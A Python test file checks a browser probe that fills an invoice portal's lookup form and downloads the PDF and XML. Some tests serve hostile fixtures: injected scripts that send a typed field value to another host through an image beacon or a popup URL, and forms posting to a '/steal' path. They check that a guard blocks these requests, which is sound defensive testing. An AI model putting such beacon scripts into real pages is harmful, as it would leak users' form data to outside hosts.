"""Integration tests for filling the portal's form once and downloading (D193)."""

from __future__ import annotations

import hashlib
import io
import os
import zipfile
from collections.abc import AsyncIterator
from dataclasses import dataclass, field
from datetime import date
from decimal import Decimal
from pathlib import Path
from typing import Any, cast
from urllib.parse import urlsplit

import pytest
import pytest_asyncio
from playwright.async_api import Browser, Page, Request, Route, WebSocketRoute, async_playwright

from invoicebot.config.models import MediaMaxBytes
from invoicebot.fetchers.base import FetchInvoice
from invoicebot.fetchers.browser import probe_form
from invoicebot.fetchers.browser.probe_fill import _WEBSOCKET, _guard, probe
from invoicebot.fetchers.browser.probe_protocol import ProbeOutcome, ProbeReport, ProbeRequest

_PORTAL = "https://portal.example.test"
_OTHER = "https://elsewhere.test"
_PDF = b"%PDF-1.4 synthetic pdf bytes"
_XML = b"<?xml version='1.0'?><Invoice/>"
_FIELDS = """
  <label for="tipo">Tipo de Documento</label>
  <select id="tipo" name="tipo"><option>Seleccione</option><option>FACTURA ELECTRONICA</option></select>
  <label for="serie">Serie</label><input id="serie" name="serie" />
  <label for="numero">N° Correlativo</label><input id="numero" name="numero" />
  <label for="fecha">Fecha de Emisión</label><input id="fecha" name="fecha" type="date" />
  <label for="total">Monto Total</label><input id="total" name="total" />
  <button id="buscar" type="submit">Buscar</button>
"""
_LINKS = '<a id="pdf" href="/doc.pdf">Descargar PDF</a><a id="xml" href="/doc.xml">Descargar XML</a>'
_INVOICE_VALUES = ("20123456789", "F001", "118.50", "2026-11-05", "05/11/2026")


def _form(action: str = "/buscar", extra: str = "", method: str = "post") -> str:
    form = f'<form method="{method}" action="{action}">{_FIELDS}{extra}</form>'
    return f"<!doctype html><html><body>{form}</body></html>"


def _invoice() -> FetchInvoice:
    return FetchInvoice(
        ruc_emisor="20123456789",
        tipo="01",
        serie="F001",
        numero="123",
        fecha=date(2026, 11, 5),
        total=Decimal("118.5"),
    )


@dataclass
class _Seen:
    """Every request the portal and the other host received (D193)."""

    portal: list[Request] = field(default_factory=list)
    other: list[Request] = field(default_factory=list)

    def posts(self) -> list[Request]:
        return [r for r in self.portal if r.method == "POST"]

    def leaked(self) -> bool:
        """Whether any invoice value traveled in a URL (bodies are checked by posts())."""
        return any(
            value in r.url for r in [*self.portal, *self.other] for value in ("F001", "118.5", "20123456789")
        )


@pytest_asyncio.fixture(scope="module", loop_scope="session")
async def browser() -> AsyncIterator[Browser]:
    """A headless Chromium for this module's tests."""
    async with async_playwright() as playwright:
        launched = await playwright.chromium.launch()
        yield launched
        await launched.close()


@pytest_asyncio.fixture(loop_scope="session")
async def page(browser: Browser) -> AsyncIterator[Page]:
    """A fresh page with downloads enabled and a short timeout."""
    fresh = await browser.new_page(accept_downloads=True)
    fresh.set_default_timeout(3000)
    yield fresh
    await fresh.close()


@pytest.fixture(autouse=True)
def _short_settle(monkeypatch: pytest.MonkeyPatch) -> None:
    """D193: shorten the settle window."""
    monkeypatch.setattr(probe_form, "SETTLE_MS", 300)


async def _serve(page: Page, form: str, result: str, pdf: bytes = _PDF, xml: bytes = _XML) -> _Seen:
    """Serve the form at /consulta, the result at POST /buscar and two downloads (D193)."""
    seen = _Seen()

    async def portal(route: Route) -> None:
        seen.portal.append(route.request)
        path = urlsplit(route.request.url).path
        files = {"/doc.pdf": (pdf, "doc.pdf"), "/doc.xml": (xml, "doc.xml")}
        if path in files:
            body, name = files[path]
            headers = {"Content-Disposition": f'attachment; filename="{name}"'}
            await route.fulfill(body=body, headers=headers, content_type="application/octet-stream")
        elif path == "/consulta":
            await route.fulfill(body=form, content_type="text/html; charset=utf-8")
        else:
            await route.fulfill(body=result, content_type="text/html; charset=utf-8")

    async def other(route: Route) -> None:
        seen.other.append(route.request)
        await route.fulfill(body="elsewhere", content_type="text/html")

    await page.context.route(f"{_PORTAL}/**", portal)
    await page.context.route(f"{_OTHER}/**", other)
    return seen


def _request(tmp_path: Path, max_pdf: int = 10_000) -> ProbeRequest:
    return ProbeRequest(
        url=f"{_PORTAL}/consulta",
        invoice=_invoice(),
        out_dir=tmp_path,
        max_bytes=MediaMaxBytes(image=1000, pdf=max_pdf, xml=10_000, zip=1000),
        page_timeout_ms=1500,
    )


def _clean(report: ProbeReport) -> None:
    dumped = report.model_dump_json()
    for value in _INVOICE_VALUES:
        assert value not in dumped


@pytest.mark.asyncio(loop_scope="session")
async def test_pdf_and_xml_are_saved_with_their_hashes(page: Page, tmp_path: Path) -> None:
    """D193: both links give two files whose hashes match the served bytes."""
    seen = await _serve(page, _form(), f"<html><body>{_LINKS}</body></html>")

    report = await probe(page, _request(tmp_path))

    assert report.outcome is ProbeOutcome.OK
    assert {f.kind: f.sha256 for f in report.files} == {
        "pdf": hashlib.sha256(_PDF).hexdigest(),
        "xml": hashlib.sha256(_XML).hexdigest(),
    }
    assert (report.pdf, report.xml) == ("#pdf", "#xml")
    assert len(seen.posts()) == 1
    assert not seen.leaked()
    _clean(report)


def _zipped(data: bytes) -> bytes:
    """A zip holding one XML entry, as apisunat serves its XML (D218)."""
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        archive.writestr("20123456789-01-F001-123.XML", data)
    return buffer.getvalue()


@pytest.mark.asyncio(loop_scope="session")
async def test_d219_a_zipped_xml_is_saved_unzipped(page: Page, tmp_path: Path) -> None:
    """D219: an XML served as a zip is unzipped, as the fetch does, so it can match the invoice."""
    await _serve(page, _form(), f"<html><body>{_LINKS}</body></html>", xml=_zipped(_XML))

    report = await probe(page, _request(tmp_path))

    assert report.outcome is ProbeOutcome.OK
    xml = next(f for f in report.files if f.kind == "xml")
    assert xml.size == len(_XML)
    assert xml.sha256 == hashlib.sha256(_XML).hexdigest()


@pytest.mark.asyncio(loop_scope="session")
async def test_d219_a_bad_zip_is_technical_and_leaves_no_file(page: Page, tmp_path: Path) -> None:
    """D219: a zip with no XML entry is rejected as technical and its file removed."""
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        archive.writestr("readme.txt", b"no xml here")
    await _serve(page, _form(), f"<html><body>{_LINKS}</body></html>", xml=buffer.getvalue())

    report = await probe(page, _request(tmp_path))

    assert report.outcome is ProbeOutcome.TECHNICAL
    assert report.files == ()
    assert not any(True for _ in os.scandir(tmp_path))


@pytest.mark.asyncio(loop_scope="session")
async def test_d219_links_without_id_or_name_are_named_by_their_text(page: Page, tmp_path: Path) -> None:
    """D219: download links with no id or name, as apisunat's, are recorded by tag and visible text."""
    links = '<a href="/doc.pdf">Descargar PDF</a><a href="/doc.xml">Descargar XML</a>'
    await _serve(page, _form(), f"<html><body>{links}</body></html>")

    report = await probe(page, _request(tmp_path))

    assert report.outcome is ProbeOutcome.OK
    assert (report.pdf, report.xml) == ("a:has-text('Descargar PDF')", "a:has-text('Descargar XML')")


@pytest.mark.asyncio(loop_scope="session")
async def test_only_a_pdf_is_ok_with_one_file(page: Page, tmp_path: Path) -> None:
    """D193: a result with only a PDF link is ok with one file."""
    seen = await _serve(page, _form(), '<html><body><a id="pdf" href="/doc.pdf">PDF</a></body></html>')

    report = await probe(page, _request(tmp_path))

    assert report.outcome is ProbeOutcome.OK
    assert [f.kind for f in report.files] == ["pdf"]
    assert len(seen.posts()) == 1
    _clean(report)


@pytest.mark.asyncio(loop_scope="session")
async def test_not_found_text_is_not_found(page: Page, tmp_path: Path) -> None:
    """D193: the portal's not-found text ends as not_found with no files."""
    seen = await _serve(page, _form(), "<html><body><p>El comprobante NO SE ENCONTRÓ</p></body></html>")

    report = await probe(page, _request(tmp_path))

    assert report.outcome is ProbeOutcome.NOT_FOUND
    assert report.files == ()
    assert len(seen.posts()) == 1
    _clean(report)


@pytest.mark.asyncio(loop_scope="session")
async def test_a_page_with_nothing_is_no_download(page: Page, tmp_path: Path) -> None:
    """D193: a result with no link and no text is no_download."""
    seen = await _serve(page, _form(), "<html><body><p>Gracias</p></body></html>")

    report = await probe(page, _request(tmp_path))

    assert report.outcome is ProbeOutcome.NO_DOWNLOAD
    assert len(seen.posts()) == 1
    _clean(report)


@pytest.mark.asyncio(loop_scope="session")
@pytest.mark.parametrize("text", ["No hay registros", "No encontramos ningún documento con estos datos"])
async def test_d219_portal_phrases_are_not_found(page: Page, tmp_path: Path, text: str) -> None:
    """D219: the activate portals' not-found texts end as not_found."""
    seen = await _serve(page, _form(), f"<html><body><p>{text}</p></body></html>")

    report = await probe(page, _request(tmp_path))

    assert report.outcome is ProbeOutcome.NOT_FOUND
    assert report.files == ()
    assert len(seen.posts()) == 1
    _clean(report)


@pytest.mark.asyncio(loop_scope="session")
async def test_d219_a_page_with_neither_phrase_is_no_download(page: Page, tmp_path: Path) -> None:
    """D219: a page with neither new phrase and no link stays no_download."""
    seen = await _serve(page, _form(), "<html><body><p>Consulta procesada</p></body></html>")

    report = await probe(page, _request(tmp_path))

    assert report.outcome is ProbeOutcome.NO_DOWNLOAD
    assert len(seen.posts()) == 1
    _clean(report)


@pytest.mark.asyncio(loop_scope="session")
async def test_an_image_captcha_stops_before_typing(page: Page, tmp_path: Path) -> None:
    """D193: a captcha is reported, nothing is typed or posted."""
    seen = await _serve(page, _form(extra='<img id="captcha-image" src="/c.png" />'), "")

    report = await probe(page, _request(tmp_path))

    assert report.outcome is ProbeOutcome.CAPTCHA
    assert report.captcha == "image"
    assert seen.posts() == []
    assert not seen.leaked()
    _clean(report)


@pytest.mark.asyncio(loop_scope="session")
async def test_d219_a_captcha_report_maps_every_other_field(page: Page, tmp_path: Path) -> None:
    """D219: a PEBSA-like image captcha ends captcha with both selectors and every field mapped."""
    extra = (
        '<img src="/CaptchaImage.axd?guid=1" /><label for="cod">Código</label><input id="cod" name="cod" />'
    )
    seen = await _serve(page, _form(extra=extra), "")

    report = await probe(page, _request(tmp_path))

    assert report.outcome is ProbeOutcome.CAPTCHA
    assert (report.captcha_image, report.captcha_input) == ("img[src*='captcha' i]", "#cod")
    assert [f.value_name for f in report.fields] == ["tipo", "serie", "numero", "fecha", "total"]
    tipo = report.fields[0]
    assert tipo.labels == {"01": "FACTURA ELECTRONICA"}
    assert seen.posts() == []
    assert not seen.leaked()
    _clean(report)


@pytest.mark.asyncio(loop_scope="session")
async def test_d219_a_captcha_form_with_an_unfillable_field_names_it(page: Page, tmp_path: Path) -> None:
    """D219: a captcha form whose tipo has no fitting option ends captcha and names that field."""
    form = _form(
        extra='<img src="/CaptchaImage.axd?guid=1" /><label for="cod">Código</label><input id="cod" />'
    )
    seen = await _serve(page, form.replace("FACTURA ELECTRONICA", "GUIA DE REMISION"), "")

    report = await probe(page, _request(tmp_path))

    assert report.outcome is ProbeOutcome.CAPTCHA
    assert report.stopped_at == "Tipo de Documento"
    assert seen.posts() == []
    _clean(report)


@pytest.mark.asyncio(loop_scope="session")
async def test_d219_a_date_field_reports_its_format(page: Page, tmp_path: Path) -> None:
    """D219: a date input filled as yyyy-mm-dd reports %Y-%m-%d, a text one its placeholder's format."""
    text_date = _form().replace('type="date"', 'placeholder="dd/mm/yyyy"')
    await _serve(page, text_date, '<html><body><a id="pdf" href="/doc.pdf">PDF</a></body></html>')
    text_report = await probe(page, _request(tmp_path))
    await _serve(page, _form(), '<html><body><a id="pdf" href="/doc.pdf">PDF</a></body></html>')
    date_report = await probe(page, _request(tmp_path))

    assert [f.date_format for f in date_report.fields if f.value_name == "fecha"] == ["%Y-%m-%d"]
    assert [f.date_format for f in text_report.fields if f.value_name == "fecha"] == ["%d/%m/%Y"]
    assert [f.date_format for f in date_report.fields if f.value_name != "fecha"] == [None] * 4


@pytest.mark.asyncio(loop_scope="session")
async def test_an_unmatched_required_field_stops_before_typing(page: Page, tmp_path: Path) -> None:
    """D193: a required field we cannot fill is unmatched_field and nothing is posted."""
    seen = await _serve(
        page, _form(extra='<label for="x">Otro</label><input id="x" name="x" required />'), ""
    )

    report = await probe(page, _request(tmp_path))

    assert report.outcome is ProbeOutcome.UNMATCHED_FIELD
    assert report.stopped_at == "Otro"
    assert seen.posts() == []
    assert not seen.leaked()
    _clean(report)


@pytest.mark.asyncio(loop_scope="session")
async def test_a_required_textarea_names_its_label(page: Page, tmp_path: Path) -> None:
    """BR-S06, D193: a required textarea stops the probe as unmatched_field named by its label."""
    extra = '<label for="nota">Comentario</label><textarea id="nota" name="nota" required></textarea>'
    seen = await _serve(page, _form(extra=extra), "")

    report = await probe(page, _request(tmp_path))

    assert report.outcome is ProbeOutcome.UNMATCHED_FIELD
    assert report.stopped_at == "Comentario"
    assert seen.posts() == []
    _clean(report)


@pytest.mark.asyncio(loop_scope="session")
async def test_a_tipo_text_input_names_its_label(page: Page, tmp_path: Path) -> None:
    """BR-S06, D193: a tipo the probe cannot type stops it as unmatched_field named by its label."""
    tipo_select = _FIELDS.split("\n")[2]
    fields = _FIELDS.replace(tipo_select, '  <input id="tipo" name="tipo" />')
    html = f'<!doctype html><html><body><form method="post" action="/buscar">{fields}</form></body></html>'
    seen = await _serve(page, html, "")

    report = await probe(page, _request(tmp_path))

    assert report.outcome is ProbeOutcome.UNMATCHED_FIELD
    assert report.stopped_at == "Tipo de Documento"
    assert seen.posts() == []
    _clean(report)


@pytest.mark.asyncio(loop_scope="session")
async def test_a_form_without_a_submit_is_no_submit(page: Page, tmp_path: Path) -> None:
    """BR-S06, D193: a form with no submit control the probe can name is no_submit, nothing typed."""
    fields = _FIELDS.replace('<button id="buscar" type="submit">Buscar</button>', "")
    html = f'<!doctype html><html><body><form method="post" action="/buscar">{fields}</form></body></html>'
    seen = await _serve(page, html, "")

    report = await probe(page, _request(tmp_path))

    assert report.outcome is ProbeOutcome.NO_SUBMIT
    assert report.stopped_at is None
    assert seen.posts() == []
    _clean(report)


@pytest.mark.asyncio(loop_scope="session")
async def test_a_form_posting_to_another_host_sends_nothing(page: Page, tmp_path: Path) -> None:
    """D193: a non-GET request to another host is aborted, so nothing reaches it."""
    seen = await _serve(page, _form(action=f"{_OTHER}/steal"), "")

    report = await probe(page, _request(tmp_path))

    assert report.outcome is ProbeOutcome.NO_DOWNLOAD
    assert seen.other == []
    assert seen.posts() == []
    _clean(report)


@pytest.mark.asyncio(loop_scope="session")
async def test_a_get_form_to_another_host_sends_nothing(page: Page, tmp_path: Path) -> None:
    """D193: once values are typed, a GET to another host is aborted too, so no value leaves in its URL."""
    seen = await _serve(page, _form(action=f"{_OTHER}/steal", method="get"), "")

    report = await probe(page, _request(tmp_path))

    assert report.outcome is ProbeOutcome.NO_DOWNLOAD
    assert seen.other == []
    assert not seen.leaked()
    _clean(report)


@pytest.mark.asyncio(loop_scope="session")
async def test_page_script_sending_a_value_to_another_host_is_aborted(page: Page, tmp_path: Path) -> None:
    """D193: a script that copies a typed value into a request to another host reaches nothing."""
    beacon = (
        "<script>document.addEventListener('submit', () => {"
        f"new Image().src = '{_OTHER}/b?v=' + document.getElementById('serie').value;"
        "}, true);</script>"
    )
    seen = await _serve(page, _form(extra=beacon), "<html><body>nada</body></html>")

    report = await probe(page, _request(tmp_path))

    assert seen.other == []
    assert not seen.leaked()
    _clean(report)


@pytest.mark.asyncio(loop_scope="session")
async def test_a_popup_sending_a_value_to_another_host_is_aborted(page: Page, tmp_path: Path) -> None:
    """D193: a popup the page opens with a typed value in its URL reaches nothing either."""
    popup = (
        "<script>document.addEventListener('submit', () => {"
        f"window.open('{_OTHER}/p?v=' + document.getElementById('serie').value);"
        "}, true);</script>"
    )
    seen = await _serve(page, _form(extra=popup), "<html><body>nada</body></html>")

    report = await probe(page, _request(tmp_path))

    assert seen.other == []
    assert not seen.leaked()
    _clean(report)


@pytest.mark.asyncio(loop_scope="session")
async def test_a_pdf_over_the_limit_is_technical_and_leaves_no_file(page: Page, tmp_path: Path) -> None:
    """D193: a PDF over max_bytes is technical and out_dir stays empty."""
    seen = await _serve(page, _form(), f"<html><body>{_LINKS}</body></html>")

    report = await probe(page, _request(tmp_path, max_pdf=5))

    assert report.outcome is ProbeOutcome.TECHNICAL
    assert report.files == ()
    assert not any(True for _ in os.scandir(tmp_path))
    assert len(seen.posts()) == 1
    _clean(report)


_APPROVED = "comprobantes.facturactiva.com"


class _FakeContext:
    """Captures the handlers the guard registers on the context."""

    def __init__(self) -> None:
        self.handlers: dict[str, Any] = {}

    async def route(self, pattern: str, handler: Any) -> None:
        self.handlers["http"] = handler

    async def route_web_socket(self, pattern: str, handler: Any) -> None:
        self.handlers["ws"] = handler


class _FakePage:
    def __init__(self) -> None:
        self.context = _FakeContext()


@dataclass
class _FakeRequest:
    url: str
    method: str


@dataclass
class _FakeRoute:
    request: _FakeRequest
    calls: list[str] = field(default_factory=list)

    async def fallback(self) -> None:
        self.calls.append("fallback")

    async def abort(self) -> None:
        self.calls.append("abort")


@dataclass
class _FakeSocket:
    url: str
    calls: list[str] = field(default_factory=list)

    def connect_to_server(self) -> None:
        self.calls.append("connect")

    async def close(self) -> None:
        self.calls.append("close")


async def _guarded() -> tuple[_FakeContext, list[str]]:
    page = _FakePage()
    blocked: list[str] = []
    await _guard(cast("Page", page), _APPROVED, blocked)
    return page.context, blocked


async def _send(context: _FakeContext, url: str, method: str = "GET") -> _FakeRoute:
    route = _FakeRoute(_FakeRequest(url, method))
    await context.handlers["http"](cast("Route", route))
    return route


async def _connect(context: _FakeContext, url: str) -> _FakeSocket:
    socket = _FakeSocket(url)
    await context.handlers["ws"](cast("WebSocketRoute", socket))
    return socket


@pytest.mark.asyncio(loop_scope="session")
async def test_d193_d221_a_sibling_host_of_the_same_site_is_let_through() -> None:
    """D193, D221: a request to another host of the taught host's site falls back, not blocked."""
    context, blocked = await _guarded()

    route = await _send(context, "https://api.terceros.facturactiva.com/x")

    assert route.calls == ["fallback"]
    assert blocked == []


@pytest.mark.asyncio(loop_scope="session")
async def test_d193_d221_a_lookalike_host_is_aborted_and_noted_by_method() -> None:
    """D193, D221: a request to a lookalike host is aborted and only its method is noted."""
    context, blocked = await _guarded()

    route = await _send(context, "https://evil-facturactiva.com/x", "POST")

    assert route.calls == ["abort"]
    assert blocked == ["POST"]


@pytest.mark.asyncio(loop_scope="session")
async def test_d193_d221_websockets_follow_the_same_site_rule() -> None:
    """D193, D221: a WebSocket to the same site connects, one to another site is closed and noted."""
    context, blocked = await _guarded()

    same = await _connect(context, "wss://api.terceros.facturactiva.com/s")
    assert same.calls == ["connect"]
    assert blocked == []

    other = await _connect(context, "wss://other.example/s")
    assert other.calls == ["close"]
    assert blocked == [_WEBSOCKET]
